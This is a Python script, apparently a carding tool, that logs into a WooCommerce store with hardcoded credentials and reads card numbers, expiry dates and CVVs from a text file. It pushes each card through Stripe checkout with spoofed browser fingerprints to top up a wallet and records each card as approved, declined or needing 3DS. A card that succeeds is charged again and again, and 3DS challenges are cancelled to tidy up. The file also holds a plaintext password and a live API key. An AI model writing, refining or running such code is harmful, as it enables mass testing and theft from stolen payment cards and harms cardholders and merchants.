import requests
import re
import json
import os
import sys
import time
import uuid
import random
import string
from datetime import datetime
from urllib.parse import quote, urlencode

# ─────────────────────────── CONFIG ───────────────────────────
SITE_URL = "https://buyshazam.com"
USERNAME = "sanjuraj"
PASSWORD = "Vicky@123#"
BILLING_EMAIL = "kamalxd@gmail.com"
BILLING_COUNTRY = "US"
WALLET_AMOUNT = "5"  # amount to add each time
STRIPE_PK = "pk_live_51JUw0eCELCJaLCJgwpBrtaZ9VeLeHbfWzL59v6RIezOXU5Y7uLBDXmtuN4k9PTPh84xJSWEpRzYIktw0mFDOD1kp00S63DKna9"
STRIPE_VERSION = "2024-06-20"
CC_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "cc.txt")
COOKIE_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "cookies.json")
DEBUG = False  # set True to see all debug output

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/145.0.0.0 Safari/537.36"

# ─────────────────────────── COLORS ───────────────────────────
class C:
    RED = "\033[91m"
    GREEN = "\033[92m"
    YELLOW = "\033[93m"
    CYAN = "\033[96m"
    WHITE = "\033[97m"
    GRAY = "\033[90m"
    BOLD = "\033[1m"
    R = "\033[0m"

def init_colors():
    if sys.platform == "win32":
        os.system("")  # enables ANSI on Windows 10+

# ─────────────────────────── HELPERS ───────────────────────────
def gen_stripe_id():
    """Generate a stripe-style UUID (uuid + 6 hex chars)"""
    return str(uuid.uuid4()) + ''.join(random.choices('0123456789abcdef', k=6))

def gen_uuid():
    return str(uuid.uuid4())

def parse_cc(line):
    """Parse CC line: number|month|year|cvv"""
    line = line.strip()
    if not line or '|' not in line:
        return None
    parts = line.split('|')
    if len(parts) < 4:
        return None
    number = parts[0].strip()
    month = parts[1].strip().lstrip('0') or '1'
    year = parts[2].strip()
    cvv = parts[3].strip()
    # normalize year to 2 digit
    if len(year) == 4:
        year_2d = year[2:]
    elif len(year) == 2:
        year_2d = year
    else:
        year_2d = year
    # normalize month for display
    month_padded = month.zfill(2)
    year_display = year if len(year) == 4 else f"20{year}"
    return {
        'number': number,
        'month': month,
        'month_padded': month_padded,
        'year_2d': year_2d,
        'year_full': year_display,
        'cvv': cvv,
        'raw': f"{number}|{month_padded}|{year_display}|{cvv}"
    }

def format_card_number(num):
    """Format card number with spaces every 4 digits for Stripe"""
    return ' '.join([num[i:i+4] for i in range(0, len(num), 4)])

def extract_nonce(html, name):
    """Extract a WooCommerce nonce from HTML by input name"""
    pattern = rf'name="{re.escape(name)}"[^>]*value="([^"]*)"'
    m = re.search(pattern, html)
    if m:
        return m.group(1)
    # try id-based
    pattern2 = rf'id="{re.escape(name)}"[^>]*value="([^"]*)"'
    m2 = re.search(pattern2, html)
    if m2:
        return m2.group(1)
    return None

def log(msg, color=C.WHITE):
    if DEBUG:
        ts = datetime.now().strftime("%H:%M:%S")
        print(f"{C.GRAY}[{ts}]{C.R} {color}{msg}{C.R}")

def log_result(cc_raw, result, color):
    print(f"{color}{C.BOLD}{cc_raw} ➜ {result}{C.R}")

# ─────────────────────────── SESSION ───────────────────────────
class BuyShazamBot:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'user-agent': UA,
            'accept-language': 'en-GB-oxendict,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
            'sec-ch-ua': '"Not:A-Brand";v="99", "Google Chrome";v="145", "Chromium";v="145"',
            'sec-ch-ua-mobile': '?0',
            'sec-ch-ua-platform': '"Windows"',
        })
        self.stripe_mid = gen_stripe_id()
        self.stripe_sid = gen_stripe_id()
        self.guid = gen_stripe_id()
        self.client_session_id = gen_uuid()
        self.checkout_nonce = None
        self.ajax_nonce = None
        self.session_start_time = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        self.page_count = 1

    # ── Cookie persistence ──
    def save_cookies(self):
        cookies_list = []
        for cookie in self.session.cookies:
            cookies_list.append({
                'name': cookie.name,
                'value': cookie.value,
                'domain': cookie.domain,
                'path': cookie.path,
            })
        with open(COOKIE_FILE, 'w') as f:
            json.dump(cookies_list, f, indent=2)
        log("Cookies saved", C.GRAY)

    def load_cookies(self):
        if not os.path.exists(COOKIE_FILE):
            return False
        try:
            with open(COOKIE_FILE, 'r') as f:
                cookies_list = json.load(f)
            for c in cookies_list:
                self.session.cookies.set(
                    c['name'], c['value'],
                    domain=c.get('domain', ''),
                    path=c.get('path', '/')
                )
            log("Cookies loaded from file", C.CYAN)
            return True
        except:
            return False

    # ── Check if logged in ──
    def is_logged_in(self):
        log("Checking login status...", C.GRAY)
        try:
            r = self.session.get(f"{SITE_URL}/my-account/woo-wallet/", headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'none',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
            }, allow_redirects=True, timeout=30)
            self.page_count += 1
            if 'woocommerce-login-nonce' in r.text:
                return False
            if 'woo-wallet-my-wallet' in r.text or 'Current wallet balance' in r.text or 'wallet_balance' in r.text:
                return True
            # check if logged in cookie exists
            for cookie in self.session.cookies:
                if 'wordpress_logged_in' in cookie.name:
                    return True
            return False
        except Exception as e:
            log(f"Login check error: {e}", C.RED)
            return False

    # ── Login ──
    def login(self):
        log("Logging in...", C.CYAN)
        # Step 1: GET login page to extract nonce
        try:
            r = self.session.get(f"{SITE_URL}/my-account/woo-wallet/", headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'none',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
            }, timeout=30)
            self.page_count += 1
        except Exception as e:
            log(f"Failed to load login page: {e}", C.RED)
            return False

        login_nonce = extract_nonce(r.text, 'woocommerce-login-nonce')
        if not login_nonce:
            log("Could not extract login nonce!", C.RED)
            return False
        log(f"Login nonce: {login_nonce}", C.GRAY)

        # Step 2: POST login
        try:
            r = self.session.post(f"{SITE_URL}/my-account/woo-wallet/", headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'cache-control': 'max-age=0',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': SITE_URL,
                'referer': f'{SITE_URL}/my-account/woo-wallet/',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
            }, data={
                'username': USERNAME,
                'password': PASSWORD,
                'rememberme': 'forever',
                'woocommerce-login-nonce': login_nonce,
                '_wp_http_referer': '/my-account/woo-wallet/',
                'login': 'Log in',
            }, allow_redirects=True, timeout=30)
            self.page_count += 1
        except Exception as e:
            log(f"Login POST failed: {e}", C.RED)
            return False

        # Check if login succeeded
        logged_in = False
        for cookie in self.session.cookies:
            if 'wordpress_logged_in' in cookie.name:
                logged_in = True
                break

        if logged_in:
            log("Login successful!", C.GREEN)
            self.save_cookies()
            return True
        else:
            log("Login failed - check credentials", C.RED)
            return False

    # ── Add Funds (adds wallet topup to cart) ──
    def add_funds(self):
        log(f"Adding ${WALLET_AMOUNT} to wallet...", C.CYAN)

        # Step 1: GET the add funds page to extract nonce
        try:
            r = self.session.get(f"{SITE_URL}/my-account/woo-wallet/add/", headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'referer': f'{SITE_URL}/my-account/woo-wallet/',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
            }, timeout=30)
            self.page_count += 1
        except Exception as e:
            log(f"Failed to load add funds page: {e}", C.RED)
            return False

        # check if redirected to login
        if 'woocommerce-login-nonce' in r.text:
            log("Session expired, need to re-login", C.YELLOW)
            return None  # signal to re-login

        topup_nonce = extract_nonce(r.text, 'woo_wallet_topup')
        if not topup_nonce:
            log("Could not extract wallet topup nonce!", C.RED)
            return False
        log(f"Topup nonce: {topup_nonce}", C.GRAY)

        # Step 2: POST to add funds
        try:
            r = self.session.post(f"{SITE_URL}/my-account/woo-wallet/add/", headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'cache-control': 'max-age=0',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': SITE_URL,
                'referer': f'{SITE_URL}/my-account/woo-wallet/add/',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
            }, data={
                'woo_wallet_balance_to_add': WALLET_AMOUNT,
                'woo_wallet_topup': topup_nonce,
                '_wp_http_referer': '/my-account/woo-wallet/add/',
                'woo_add_to_wallet': 'Add Funds',
            }, allow_redirects=True, timeout=30)
            self.page_count += 1
        except Exception as e:
            log(f"Add funds POST failed: {e}", C.RED)
            return False

        log("Funds added to cart", C.GREEN)
        return True

    # ── Get Checkout Page ──
    def get_checkout(self):
        log("Loading checkout page...", C.CYAN)
        try:
            r = self.session.get(f"{SITE_URL}/checkout/", headers={
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'referer': f'{SITE_URL}/my-account/woo-wallet/add/',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
            }, timeout=30)
            self.page_count += 1
        except Exception as e:
            log(f"Failed to load checkout: {e}", C.RED)
            return False

        if 'woocommerce-login-nonce' in r.text:
            log("Session expired at checkout", C.YELLOW)
            return None

        self.checkout_nonce = extract_nonce(r.text, 'woocommerce-process-checkout-nonce')
        if not self.checkout_nonce:
            log("Could not extract checkout nonce (cart may be empty)", C.YELLOW)
            return 'empty_cart'
        log(f"Checkout nonce: {self.checkout_nonce}", C.GRAY)

        # Try to extract ajax nonce from page (wc_stripe_params or similar)
        nonce_match = re.search(r'"nonce":"([a-f0-9]+)"', r.text)
        if nonce_match:
            self.ajax_nonce = nonce_match.group(1)
        else:
            # fallback: extract from the response after checkout placement
            self.ajax_nonce = None

        return True

    # ── Create Stripe Payment Method ──
    def create_payment_method(self, cc):
        log(f"Creating payment method for ***{cc['number'][-4:]}", C.CYAN)

        card_formatted = format_card_number(cc['number'])
        time_on_page = random.randint(30000, 120000)
        elements_session_id = gen_uuid()

        data_parts = {
            'billing_details[email]': BILLING_EMAIL,
            'billing_details[address][country]': BILLING_COUNTRY,
            'type': 'card',
            'card[number]': card_formatted,
            'card[cvc]': cc['cvv'],
            'card[exp_year]': cc['year_2d'],
            'card[exp_month]': cc['month'],
            'allow_redisplay': 'unspecified',
            'payment_user_agent': 'stripe.js/d8c0f820e6; stripe-js-v3/d8c0f820e6; payment-element; deferred-intent',
            'referrer': SITE_URL,
            'time_on_page': str(time_on_page),
            'client_attribution_metadata[client_session_id]': self.client_session_id,
            'client_attribution_metadata[merchant_integration_source]': 'elements',
            'client_attribution_metadata[merchant_integration_subtype]': 'payment-element',
            'client_attribution_metadata[merchant_integration_version]': '2021',
            'client_attribution_metadata[payment_intent_creation_flow]': 'deferred',
            'client_attribution_metadata[payment_method_selection_flow]': 'merchant_specified',
            'client_attribution_metadata[elements_session_config_id]': elements_session_id,
            'client_attribution_metadata[merchant_integration_additional_elements][0]': 'payment',
            'guid': self.guid,
            'muid': self.stripe_mid,
            'sid': self.stripe_sid,
            'key': STRIPE_PK,
            '_stripe_version': STRIPE_VERSION,
        }

        data_str = urlencode(data_parts)

        try:
            r = requests.post('https://api.stripe.com/v1/payment_methods', headers={
                'accept': 'application/json',
                'accept-language': 'en-GB-oxendict,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://js.stripe.com',
                'referer': 'https://js.stripe.com/',
                'sec-ch-ua': '"Not:A-Brand";v="99", "Google Chrome";v="145", "Chromium";v="145"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-site',
                'user-agent': UA,
            }, data=data_str, timeout=30)
            result = r.json()
        except Exception as e:
            log(f"Stripe PM creation failed: {e}", C.RED)
            return None

        if 'id' in result:
            pm_id = result['id']
            brand = result.get('card', {}).get('brand', 'unknown')
            log(f"Payment method created: {pm_id} ({brand})", C.GREEN)
            return pm_id
        else:
            error_msg = result.get('error', {}).get('message', 'Unknown error')
            log(f"PM creation error: {error_msg}", C.RED)
            return None

    # ── Place Order ──
    def place_order(self, pm_id):
        log("Placing order...", C.CYAN)

        pages = str(self.page_count)
        session_entry = f'{SITE_URL}/'

        # Build the checkout data (matching WooCommerce's format)
        data_parts = [
            ('wc_order_attribution_source_type', 'typein'),
            ('wc_order_attribution_referrer', '(none)'),
            ('wc_order_attribution_utm_campaign', '(none)'),
            ('wc_order_attribution_utm_source', '(direct)'),
            ('wc_order_attribution_utm_medium', '(none)'),
            ('wc_order_attribution_utm_content', '(none)'),
            ('wc_order_attribution_utm_id', '(none)'),
            ('wc_order_attribution_utm_term', '(none)'),
            ('wc_order_attribution_utm_source_platform', '(none)'),
            ('wc_order_attribution_utm_creative_format', '(none)'),
            ('wc_order_attribution_utm_marketing_tactic', '(none)'),
            ('wc_order_attribution_session_entry', session_entry),
            ('wc_order_attribution_session_start_time', self.session_start_time),
            ('wc_order_attribution_session_pages', pages),
            ('wc_order_attribution_session_count', '1'),
            ('wc_order_attribution_user_agent', UA),
            # duplicate set (WooCommerce does this)
            ('wc_order_attribution_source_type', 'typein'),
            ('wc_order_attribution_referrer', '(none)'),
            ('wc_order_attribution_utm_campaign', '(none)'),
            ('wc_order_attribution_utm_source', '(direct)'),
            ('wc_order_attribution_utm_medium', '(none)'),
            ('wc_order_attribution_utm_content', '(none)'),
            ('wc_order_attribution_utm_id', '(none)'),
            ('wc_order_attribution_utm_term', '(none)'),
            ('wc_order_attribution_utm_source_platform', '(none)'),
            ('wc_order_attribution_utm_creative_format', '(none)'),
            ('wc_order_attribution_utm_marketing_tactic', '(none)'),
            ('wc_order_attribution_session_entry', session_entry),
            ('wc_order_attribution_session_start_time', self.session_start_time),
            ('wc_order_attribution_session_pages', pages),
            ('wc_order_attribution_session_count', '1'),
            ('wc_order_attribution_user_agent', UA),
            ('billing_email', BILLING_EMAIL),
            ('billing_country', BILLING_COUNTRY),
            ('order_comments', ''),
            ('payment_method', 'stripe'),
            ('wc-stripe-payment-method-upe', ''),
            ('wc_stripe_selected_upe_payment_type', ''),
            ('wc-stripe-is-deferred-intent', '1'),
            ('woocommerce-process-checkout-nonce', self.checkout_nonce),
            ('_wp_http_referer', '/?wc-ajax=update_order_review'),
            ('wc-stripe-payment-method', pm_id),
        ]

        data_str = urlencode(data_parts)

        try:
            r = self.session.post(f"{SITE_URL}/", params={'wc-ajax': 'checkout'}, headers={
                'accept': 'application/json, text/javascript, */*; q=0.01',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': SITE_URL,
                'referer': f'{SITE_URL}/checkout/',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'x-requested-with': 'XMLHttpRequest',
            }, data=data_str, timeout=30)
            self.page_count += 1
            result = r.json()
        except Exception as e:
            log(f"Checkout failed: {e}", C.RED)
            return None

        if result.get('result') == 'success':
            redirect = result.get('redirect', '')
            order_id = result.get('order_id')
            log(f"Order placed: #{order_id}", C.GREEN)

            # Parse redirect: #wc-stripe-confirm-pi:{order_id}:{client_secret}:{ajax_nonce}
            parts = redirect.split(':')
            if len(parts) >= 4:
                # reconstruct client_secret (it contains colons in the PI ID)
                # format: #wc-stripe-confirm-pi : order_id : pi_xxx_secret_xxx : ajax_nonce
                client_secret = parts[2]
                ajax_nonce = parts[3]
                pi_id = client_secret.split('_secret_')[0]

                self.ajax_nonce = ajax_nonce

                return {
                    'order_id': order_id,
                    'pi_id': pi_id,
                    'client_secret': client_secret,
                    'ajax_nonce': ajax_nonce,
                    'pm_id': result.get('payment_method', ''),
                }
            else:
                log(f"Could not parse redirect: {redirect}", C.RED)
                return None
        elif result.get('result') == 'failure':
            messages = result.get('messages', '')
            # extract text from HTML messages
            clean = re.sub(r'<[^>]+>', '', messages).strip()
            log(f"Order failed: {clean}", C.RED)
            return 'declined'
        else:
            log(f"Unexpected checkout response: {result}", C.RED)
            return None

    # ── Confirm Payment Intent ──
    def confirm_payment(self, order_info):
        log("Confirming payment intent...", C.CYAN)

        data_parts = {
            'use_stripe_sdk': 'true',
            'mandate_data[customer_acceptance][type]': 'online',
            'mandate_data[customer_acceptance][online][infer_from_client]': 'true',
            'key': STRIPE_PK,
            '_stripe_version': STRIPE_VERSION,
            'client_attribution_metadata[client_session_id]': self.client_session_id,
            'client_attribution_metadata[merchant_integration_source]': 'l1',
            'client_secret': order_info['client_secret'],
        }

        data_str = urlencode(data_parts)

        try:
            r = requests.post(
                f"https://api.stripe.com/v1/payment_intents/{order_info['pi_id']}/confirm",
                headers={
                    'accept': 'application/json',
                    'accept-language': 'en-GB-oxendict,en-GB;q=0.9,en-US;q=0.8,en;q=0.7',
                    'content-type': 'application/x-www-form-urlencoded',
                    'origin': 'https://js.stripe.com',
                    'referer': 'https://js.stripe.com/',
                    'sec-ch-ua': '"Not:A-Brand";v="99", "Google Chrome";v="145", "Chromium";v="145"',
                    'sec-ch-ua-mobile': '?0',
                    'sec-ch-ua-platform': '"Windows"',
                    'sec-fetch-dest': 'empty',
                    'sec-fetch-mode': 'cors',
                    'sec-fetch-site': 'same-site',
                    'user-agent': UA,
                },
                data=data_str,
                timeout=30
            )
            result = r.json()
        except Exception as e:
            log(f"Confirm failed: {e}", C.RED)
            return 'error'

        status = result.get('status', '')
        log(f"Payment status: {status}", C.GRAY)

        if status == 'succeeded':
            return 'success'
        elif status == 'requires_action':
            next_action = result.get('next_action', {})
            action_type = next_action.get('type', '')
            if action_type == 'use_stripe_sdk':
                sdk_data = next_action.get('use_stripe_sdk', {})
                source_3ds = sdk_data.get('three_d_secure_2_source', '')
                if source_3ds:
                    # Do 3DS authenticate + source_cancel to cleanup
                    self._handle_3ds_cleanup(order_info, source_3ds)
                return '3ds'
            return '3ds'
        elif status == 'requires_payment_method':
            # check for decline error
            error = result.get('last_payment_error', {})
            error_msg = error.get('message', 'Card declined')
            log(f"Decline reason: {error_msg}", C.GRAY)
            return 'declined'
        else:
            # check for error
            error = result.get('error', {})
            if error:
                error_msg = error.get('message', 'Payment error')
                error_code = error.get('code', '')
                if error_code == 'card_declined':
                    decline_code = error.get('decline_code', '')
                    log(f"Card declined: {error_msg} ({decline_code})", C.GRAY)
                    return 'declined'
                log(f"Payment error: {error_msg}", C.RED)
                return 'declined'
            return 'error'

    def _handle_3ds_cleanup(self, order_info, source_3ds):
        """Authenticate + source_cancel to cleanup 3DS order"""
        log("Handling 3DS cleanup...", C.GRAY)

        # Step 1: 3DS2 authenticate
        try:
            auth_data = urlencode({
                'source': source_3ds,
                'browser': json.dumps({
                    "fingerprintAttempted": True,
                    "fingerprintData": None,
                    "challengeWindowSize": None,
                    "threeDSCompInd": "Y",
                    "browserJavaEnabled": False,
                    "browserJavascriptEnabled": True,
                    "browserLanguage": "en-GB-oxendict",
                    "browserColorDepth": "32",
                    "browserScreenHeight": "864",
                    "browserScreenWidth": "1536",
                    "browserTZ": "-300",
                    "browserUserAgent": UA,
                }),
                'one_click_authn_device_support[hosted]': 'false',
                'one_click_authn_device_support[same_origin_frame]': 'false',
                'one_click_authn_device_support[spc_eligible]': 'true',
                'one_click_authn_device_support[webauthn_eligible]': 'true',
                'one_click_authn_device_support[publickey_credentials_get_allowed]': 'true',
                'key': STRIPE_PK,
                '_stripe_version': STRIPE_VERSION,
            })

            requests.post('https://api.stripe.com/v1/3ds2/authenticate',
                headers={
                    'accept': 'application/json',
                    'content-type': 'application/x-www-form-urlencoded',
                    'origin': 'https://js.stripe.com',
                    'referer': 'https://js.stripe.com/',
                    'user-agent': UA,
                },
                data=auth_data, timeout=15
            )
        except:
            pass

        # Step 2: source_cancel
        try:
            requests.post(
                f"https://api.stripe.com/v1/payment_intents/{order_info['pi_id']}/source_cancel",
                headers={
                    'accept': 'application/json',
                    'content-type': 'application/x-www-form-urlencoded',
                    'origin': 'https://js.stripe.com',
                    'referer': 'https://js.stripe.com/',
                    'user-agent': UA,
                },
                data=urlencode({
                    'source': source_3ds,
                    'key': STRIPE_PK,
                    '_stripe_version': STRIPE_VERSION,
                }), timeout=15
            )
        except:
            pass

    def update_order_status(self, order_info):
        """Update WooCommerce order status after payment result"""
        log("Updating order status...", C.GRAY)
        ajax_nonce = order_info.get('ajax_nonce', self.ajax_nonce or '')
        try:
            self.session.post(f"{SITE_URL}/", params={'wc-ajax': 'wc_stripe_update_order_status'}, headers={
                'accept': '*/*',
                'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                'origin': SITE_URL,
                'referer': f'{SITE_URL}/checkout/',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'same-origin',
                'x-requested-with': 'XMLHttpRequest',
            }, data={
                'order_id': str(order_info['order_id']),
                'intent_id': order_info['pi_id'],
                'payment_method_id': '',
                '_ajax_nonce': ajax_nonce,
            }, timeout=15)
        except:
            pass

    # ── Main Flow for a Single CC ──
    def process_cc(self, cc):
        """Process a single CC. Returns: 'success', 'declined', '3ds', 'error'"""

        # Step 1: Create payment method
        pm_id = self.create_payment_method(cc)
        if not pm_id:
            return 'declined'

        # Step 2: Place order
        order_result = self.place_order(pm_id)
        if order_result == 'declined':
            return 'declined'
        if order_result is None:
            return 'error'

        order_info = order_result

        # Step 3: Confirm payment
        result = self.confirm_payment(order_info)

        # Step 4: Update order status on site
        self.update_order_status(order_info)

        return result


# ─────────────────────────── MAIN ───────────────────────────
def main():
    init_colors()

    print(f"{C.CYAN}{C.BOLD}BuyShazam Wallet Auto-Funder{C.R}\n")

    # Load CCs
    if not os.path.exists(CC_FILE):
        log(f"CC file not found: {CC_FILE}", C.RED)
        return

    with open(CC_FILE, 'r') as f:
        lines = f.readlines()

    cards = []
    for line in lines:
        cc = parse_cc(line)
        if cc:
            cards.append(cc)

    if not cards:
        log("No valid CCs found in cc.txt", C.RED)
        return

    log(f"Loaded {len(cards)} cards from cc.txt", C.CYAN)

    # Init bot
    bot = BuyShazamBot()

    # Try loading cookies first
    cookies_loaded = bot.load_cookies()

    if cookies_loaded and bot.is_logged_in():
        log("Already logged in with saved cookies", C.GREEN)
    else:
        log("Need to login fresh", C.YELLOW)
        if not bot.login():
            log("Login failed, exiting", C.RED)
            return

    # Process cards
    cc_index = 0
    need_add_funds = True
    need_checkout = True

    while cc_index < len(cards):
        cc = cards[cc_index]

        # Add funds if needed (first run or after success or after cart cleared)
        if need_add_funds:
            add_result = bot.add_funds()
            if add_result is None:
                # session expired, re-login
                log("Re-logging in...", C.YELLOW)
                bot.session.cookies.clear()
                if not bot.login():
                    log("Re-login failed, exiting", C.RED)
                    return
                add_result = bot.add_funds()
                if not add_result:
                    log("Add funds failed after re-login", C.RED)
                    return
            elif not add_result:
                log("Add funds failed, retrying...", C.YELLOW)
                time.sleep(2)
                continue
            need_add_funds = False
            need_checkout = True

        # Get checkout page if needed
        if need_checkout:
            checkout_result = bot.get_checkout()
            if checkout_result is None:
                # session expired
                log("Re-logging in...", C.YELLOW)
                bot.session.cookies.clear()
                if not bot.login():
                    log("Re-login failed, exiting", C.RED)
                    return
                need_add_funds = True
                continue
            elif checkout_result == 'empty_cart':
                # cart got cleared, need to re-add funds
                log("Cart is empty, re-adding funds...", C.YELLOW)
                need_add_funds = True
                need_checkout = True
                continue
            elif not checkout_result:
                log("Checkout page failed, retrying...", C.YELLOW)
                time.sleep(2)
                continue
            need_checkout = False

        # Process this card
        result = bot.process_cc(cc)

        if result == 'success':
            log_result(cc['raw'], "Order Placed ✓", C.GREEN)
            # On success: loop back with SAME card, add funds again
            need_add_funds = True
            need_checkout = True
            # Don't increment cc_index → same card
            time.sleep(1)

        elif result == '3ds':
            log_result(cc['raw'], "3DS Required ⚠", C.YELLOW)
            cc_index += 1
            # Always re-add funds (cart may be cleared after order)
            need_add_funds = True
            need_checkout = True
            time.sleep(0.5)

        elif result == 'declined':
            log_result(cc['raw'], "Your card was declined ✗", C.RED)
            cc_index += 1
            need_add_funds = True
            need_checkout = True
            time.sleep(0.5)

        else:
            log_result(cc['raw'], "Error - Skipping ✗", C.RED)
            cc_index += 1
            need_add_funds = True
            need_checkout = True
            time.sleep(0.5)

    print(f"\n{C.CYAN}Done — all cards processed{C.R}")


if __name__ == '__main__':
    main()
